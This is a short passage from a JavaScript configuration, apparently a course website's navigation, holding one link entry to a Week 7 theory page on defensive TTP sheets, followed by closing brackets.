    { label: "Semana 07 — TTPs: fichas defensivas", href: "../../semana-07-eng-iam/teoria.html#ttps" }
  ]
});
